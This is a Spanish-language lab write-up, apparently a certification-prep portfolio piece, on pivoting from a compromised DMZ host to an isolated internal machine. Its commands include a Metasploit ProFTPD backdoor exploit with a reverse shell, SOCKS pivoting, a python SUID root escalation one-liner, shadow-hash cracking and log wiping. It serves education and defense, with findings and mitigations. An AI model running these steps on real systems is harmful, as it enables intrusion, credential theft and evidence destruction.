# Pentest con pivoting — De la DMZ a la red interna

🇪🇸 Español

Después del [pentest de Metasploitable2](../01-pentest-metasploitable2), del [laboratorio de Active Directory](../02-active-directory-lab) y del [pentest web de DC-1](../03-dc1-vulnhub), quería practicar una técnica distinta: el **pivoting**. La idea no era solo conseguir `root`, sino llegar hasta una máquina que **mi Kali no puede ni ver** — aislada en otra red — usando como trampolín un host intermedio que primero hay que comprometer. Monté el escenario entero en VirtualBox: dos redes segmentadas, un host con una pata en cada una (el *puente*) y una víctima interna. Este trabajo forma parte de mi preparación para la **eJPTv2** y de mi portfolio.

> **Entorno controlado y autorizado.** Todo corre en mi laboratorio, en redes aisladas de internet y de mi red de casa. Las máquinas son imágenes vulnerables de uso educativo. Ninguna de estas técnicas debe emplearse contra sistemas ajenos.

> **Confidencialidad.** Al tratarse de máquinas públicas (VulnHub), las credenciales y hashes que aparecen son del propio reto, no datos reales de nadie. No se expone ninguna información personal mía; las direcciones IP son privadas del laboratorio.

> **Informe ejecutivo (PDF).** Este writeup es la versión técnica. El informe ejecutivo, con formato profesional, niveles de severidad CVSS y mitigaciones, está aquí: **[Informe-ejecutivo-Pivoting.pdf](Informe-ejecutivo-Pivoting.pdf)**.

---

## Índice

- [1. Alcance](#1-alcance)
- [2. Metodología](#2-metodología)
- [3. Arquitectura del laboratorio](#3-arquitectura-del-laboratorio)
- [4. Reconocimiento del puente](#4-reconocimiento-del-puente)
- [5. Explotación del puente — backdoor de ProFTPD](#5-explotación-del-puente--backdoor-de-proftpd)
- [6. Montaje del pivote](#6-montaje-del-pivote)
- [7. Reconocimiento de la máquina interna](#7-reconocimiento-de-la-máquina-interna)
- [8. Acceso a la interna — listado de directorio y credenciales](#8-acceso-a-la-interna--listado-de-directorio-y-credenciales)
- [9. Escalada a root — SUID en python](#9-escalada-a-root--suid-en-python)
- [10. Post-explotación y rastro forense](#10-post-explotación-y-rastro-forense)
- [11. Resumen de hallazgos](#11-resumen-de-hallazgos)
- [12. Recomendaciones y mitigaciones](#12-recomendaciones-y-mitigaciones)
- [13. Conclusiones](#13-conclusiones)
- [14. Herramientas](#14-herramientas)

---

## 1. Alcance

- **Objetivo final:** comprometer la máquina **interna** (`10.0.3.4`), que **no es accesible directamente** desde Kali, pivotando a través del host puente.
- **Puente:** Basic Pentesting 1, con dos tarjetas de red (`10.0.2.3` / `10.0.3.3`).
- **Atacante:** Kali Linux, solo en la red DMZ (`10.0.2.15`).
- **Punto de partida:** sin credenciales. Solo se ve el puente; la red interna está oculta.
- **Autorización:** laboratorio propio, aislado de internet.

## 2. Metodología

Seguí la cadena completa de un ataque con movimiento lateral:

1. **Reconocimiento** del host accesible (el puente).
2. **Explotación** del puente hasta conseguir `root`.
3. **Pivoting** — montar una ruta y un proxy para alcanzar la red interna.
4. **Reconocimiento y explotación** de la máquina interna a través del pivote.
5. **Escalada de privilegios** en la interna hasta `root`.
6. **Post-explotación** — botín y rastro forense, con su lectura defensiva.

El hilo conductor es que la víctima interna solo existe para el atacante **después** de tomar el puente: ese es el objetivo del pivoting.

## 3. Arquitectura del laboratorio

Dos redes NAT de VirtualBox, segmentadas. El puente tiene una tarjeta en cada una; Kali solo en la DMZ; la interna solo en la red interna.

```mermaid
graph LR
    Kali[Kali · atacante<br/>10.0.2.15] -->|red-dmz 10.0.2.0/24<br/>1 · RCE ProFTPD| Puente[PUENTE · Basic Pentesting 1<br/>10.0.2.3 / 10.0.3.3<br/>dual-homed]
    Puente -->|red-interna 10.0.3.0/24<br/>2 · pivote| Toppo[Toppo 1 · víctima interna<br/>10.0.3.4]
    Kali -. sin ruta directa .-> Toppo
```

| Máquina | Rol | Redes | Direccionamiento |
|---|---|---|---|
| Kali | Atacante | red-dmz | `10.0.2.15` |
| Puente (Basic Pentesting 1) | Pasarela dual-homed | red-dmz + red-interna | `10.0.2.3` / `10.0.3.3` |
| Toppo (Toppo 1) | Víctima interna, aislada | red-interna | `10.0.3.4` |

- **red-dmz** → `10.0.2.0/24` → Kali + Puente.
- **red-interna** → `10.0.3.0/24` → Puente + Toppo, sin acceso desde Kali.

## 4. Reconocimiento del puente

Lo único que veo desde Kali es el puente. Escaneo completo de puertos y servicios:

```bash
sudo nmap -p- --open -sCV --min-rate 5000 -n 10.0.2.3
```

| Puerto | Servicio | Qué indica |
|---|---|---|
| 21 | **ProFTPD 1.3.3c** | Versión con un backdoor conocido → vía de entrada |
| 22 | OpenSSH | Acceso remoto |
| 80 | Apache | Servidor web |

La versión **1.3.3c de ProFTPD** es la pista clave: `searchsploit proftpd` la señala al instante.

## 5. Explotación del puente — backdoor de ProFTPD

ProFTPD **1.3.3c** se distribuyó en 2010 con el **código fuente troyanizado**: incluye un backdoor que ejecuta comandos al enviar `HELP ACIDBITCHEZ`, **sin autenticación**. Metasploit lo automatiza (EDB-ID 16921):

```
msf6 > use exploit/unix/ftp/proftpd_133c_backdoor
msf6 > set RHOSTS 10.0.2.3
msf6 > set LHOST 10.0.2.15
msf6 > set payload cmd/unix/reverse_perl   # el de por defecto no devolvía callback
msf6 > run
```

El payload por defecto no devolvía la conexión, así que lo cambié a `cmd/unix/reverse_perl` y la shell llegó. `whoami` confirmó que ProFTPD corría como **root**, y un `ip a` reveló lo importante: el puente tiene **dos tarjetas de red**, una en `10.0.2.3` (DMZ) y otra en `10.0.3.3` (red interna). Es dual-homed → es el trampolín.

![El backdoor de ProFTPD 1.3.3c abre una shell root en el puente; id muestra uid=0(root)](img/f1-proftpd-root.png)

Para montar el pivote con comodidad, mejoré la shell a Meterpreter:

```
msf6 > sessions -u 1
```

## 6. Montaje del pivote

Con una sesión en el puente, añadí una **ruta** a la red interna y levanté un **proxy SOCKS** para que las herramientas de Kali pudieran salir por el puente:

```
# 1) ruta a la red interna, por la sesión del puente
msf6 > run post/multi/manage/autoroute        # detecta y añade 10.0.3.0/24

# 2) proxy SOCKS
msf6 > use auxiliary/server/socks_proxy
msf6 > set VERSION 5
msf6 > set SRVPORT 1080
msf6 > run -j

# 3) proxychains → /etc/proxychains4.conf
#    (única línea activa)
socks5 127.0.0.1 1080

# 4) descubrir hosts en la red interna
msf6 > use post/multi/gather/ping_sweep
msf6 > set SESSION 2
msf6 > set RHOSTS 10.0.3.0/24
msf6 > run                                     # → aparece 10.0.3.4
```

![El ping_sweep lanzado por el pivote descubre la máquina interna en 10.0.3.4](img/f2-pivote-pingsweep.png)

> **Nota de campo — el túnel inestable.** La sesión de Meterpreter venía de un shell `reverse_perl` y era poco estable: `portfwd` y `proxychains` daban *timeouts* al tunelizar HTTP. Los módulos **nativos** de Metasploit (como `portscan/tcp`) sí respetan la ruta y funcionan. Como alternativa fiable, enumeré la interna **desde el propio puente** (*living off the land*): al estar ya en `10.0.3.0/24`, su `wget` y su `ssh` llegan directos sin tunelizar nada. Es un recordatorio de que, cuando una herramienta falla por el túnel, el propio host comprometido suele ser la vía más sólida.

## 7. Reconocimiento de la máquina interna

Escaneo de puertos de Toppo **por la ruta de Metasploit** (fiable, a diferencia de nmap por proxychains):

```
msf6 > use auxiliary/scanner/portscan/tcp
msf6 > set RHOSTS 10.0.3.4
msf6 > set PORTS 1-1000
msf6 > run
# 10.0.3.4:22  - TCP OPEN   (SSH)
# 10.0.3.4:80  - TCP OPEN   (HTTP)
# 10.0.3.4:111 - TCP OPEN   (rpcbind)
```

La web (puerto 80) es la vía más prometedora.

## 8. Acceso a la interna — listado de directorio y credenciales

Enumero la web de Toppo **desde el puente** (`wget`), que llega directo. La portada es un blog estático (*Clean Blog*, de Bootstrap). Probando rutas típicas aparece `/admin/` con el **listado de directorio activado**: el servidor muestra sus archivos, y hay un `notes.txt`.

```bash
# desde la shell del puente
wget -qO- http://10.0.3.4/admin/            # Index of /admin → notes.txt
wget -qO- http://10.0.3.4/admin/notes.txt
# "Note to myself : I need to change my password :/ 12345ted123 is too outdated..."
```

Alguien dejó su contraseña apuntada en una nota accesible por la web: **`12345ted123`**. Y el propio nombre dentro de la contraseña delata al usuario → **ted**.

![El notes.txt accesible en /admin deja la contraseña de ted escrita en claro](img/f3-admin-notes.png)

Con eso, entro por SSH. Como lo hago desde la shell "cruda" del puente, primero le doy una terminal interactiva con Python:

```bash
python -c 'import pty; pty.spawn("/bin/bash")'
ssh ted@10.0.3.4                            # contraseña: 12345ted123
```

## 9. Escalada a root — SUID en python

Ya como `ted`, busco binarios con el bit **SUID** (se ejecutan con los permisos de su dueño):

```bash
find / -perm -4000 -type f 2>/dev/null
# ... /usr/bin/python2.7
```

Aparece **`/usr/bin/python2.7` con SUID**, que no pinta nada así. Un intérprete con SUID es escalada directa: le pido que fije el UID a 0 (root) **antes** de abrir la shell ([GTFOBins](https://gtfobins.github.io/gtfobins/python/)):

```bash
/usr/bin/python2.7 -c 'import os; os.setuid(0); os.system("/bin/bash")'
id
# uid=0(root) ...
```

![Con el SUID de python2.7, os.setuid(0) abre una shell uid=0(root) en Toppo](img/f4-suid-root.png)

La `flag` de root estaba en `/root/flag.txt`. **Objetivo cumplido: root en una máquina que Kali nunca llegó a ver directamente.**

## 10. Post-explotación y rastro forense

**Botín.** Ya como root, comprobé que Toppo solo tiene una tarjeta de red (`eth0`, `10.0.3.4`): no abre una tercera red, así que no hay doble pivot. Volqué `/etc/shadow` y crackeé el hash de root (`$6$`, SHA-512 crypt) con **John + rockyou** — cayó, porque era una contraseña débil. Esto **no fue una vía de acceso** (ya era root por el SUID, F4), sino un hallazgo de **higiene de credenciales**: una contraseña así, si se reutiliza, abre la puerta a otros sistemas y a la persistencia.

**El rastro apunta al puente, no a Kali.** Como el ataque a Toppo salió del puente, sus logs culpan al puente (`10.0.3.3`), no a mi Kali:

```bash
grep sshd /var/log/auth.log
# Accepted password for ted from 10.0.3.3 port ... ssh2
```

![El auth.log de Toppo registra el login de ted desde 10.0.3.3 (el puente), no desde Kali](img/postex-authlog.png)

**La lección defensiva.** Borré las líneas de los logs (`sed`) y el `.bash_history`, pero conviene entender que **eso casi nunca funciona en un entorno maduro**: si los logs se envían a un servidor central / SIEM en tiempo real, la copia ya está fuera y no se puede "des-enviar". Con logs inmutables (*append-only*) el borrado directamente falla, y un log con un hueco es, en sí mismo, una alarma. Por eso la defensa frente al pivoting pasa por **logging centralizado e inmutable** y por **segmentar de verdad**.

## 11. Resumen de hallazgos

| Nº | Hallazgo | Resultado | CVSS | Severidad |
|----|----------|-----------|------|-----------|
| F1 | Backdoor en ProFTPD 1.3.3c (puente) | RCE como root | 9.8 | Crítica |
| F2 | Segmentación insuficiente: pivote a la red interna | Acceso lateral a 10.0.3.0/24 | 8.3 * | Alta |
| F3 | Listado de directorio con credenciales en texto claro | Acceso SSH como ted | 7.5 | Alta |
| F4 | Escalada a root por SUID en `python2.7` | Root en la interna | 7.8 | Alta |
| F5 | Contraseña de root débil (crackeable con rockyou) | Hash de root roto offline | 5.9 | Media |

\* *F2 es un riesgo arquitectónico; la puntuación es una valoración propia (estimación didáctica sobre un laboratorio), no un CVE con vector oficial. F5 se obtiene ya con root: es un hallazgo de higiene de credenciales, no una vía de escalada.*

## 12. Recomendaciones y mitigaciones

- **Parchear el FTP:** retirar ProFTPD 1.3.3c y actualizar a una versión íntegra (verificando el paquete por su firma/hash). No exponer servicios con backdoors conocidos.
- **Segmentar de verdad:** filtrar el tráfico **entre** zonas, no solo hacia internet. Evitar hosts dual-homed; si son necesarios, reforzarlos y monitorizarlos como activos críticos.
- **Cerrar el listado de directorio** en Apache (`Options -Indexes`) y no guardar credenciales en ficheros accesibles por la web.
- **Quitar el SUID** de intérpretes (`chmod u-s /usr/bin/python2.7`) y auditar el resto de binarios SUID (principio de mínimo privilegio).
- **Reforzar contraseñas:** políticas robustas y comprobación contra listas de contraseñas filtradas.
- **Logging centralizado e inmutable:** enviar los logs fuera del host en tiempo real para que el borrado local no sirva de nada.

## 13. Conclusiones

El pivoting ha sido mi primer laboratorio de **movimiento lateral** montado de cero, y me ha servido para entender que:

- **El eslabón débil no es la víctima, es el puente.** Toppo estaba bien aislada de Kali; lo que la expuso fue un host dual-homed vulnerable que unía su red con la del atacante.
- **Cuando el túnel falla, vive de la tierra.** Un Meterpreter inestable me bloqueó `portfwd` y `proxychains`; enumerar desde el propio puente (`wget`, `ssh`) fue más fiable. Tener un plan B es parte del método.
- **El pivoting también despista a la defensa:** los logs de la víctima apuntan al puente, no al atacante. Por eso la defensa necesita logging centralizado e inmutable.

## 14. Herramientas

- **VirtualBox** — virtualización y segmentación con redes NAT.
- **Kali Linux** — máquina de ataque.
- **nmap** — reconocimiento de puertos y servicios.
- **Metasploit Framework** — backdoor de ProFTPD, `autoroute`, `socks_proxy`, `portscan/tcp`, `ping_sweep`.
- **proxychains** — tunelizar herramientas por el pivote.
- **wget / ssh** — enumeración y acceso desde el host pivote.
- **John the Ripper** — crackeo del hash de root.
- **GTFOBins** — abuso del binario SUID.

---

**Máquinas:** Basic Pentesting 1 y Toppo 1 (VulnHub). · _Informe elaborado como parte del portfolio de pentest y de la preparación para la certificación eJPTv2._
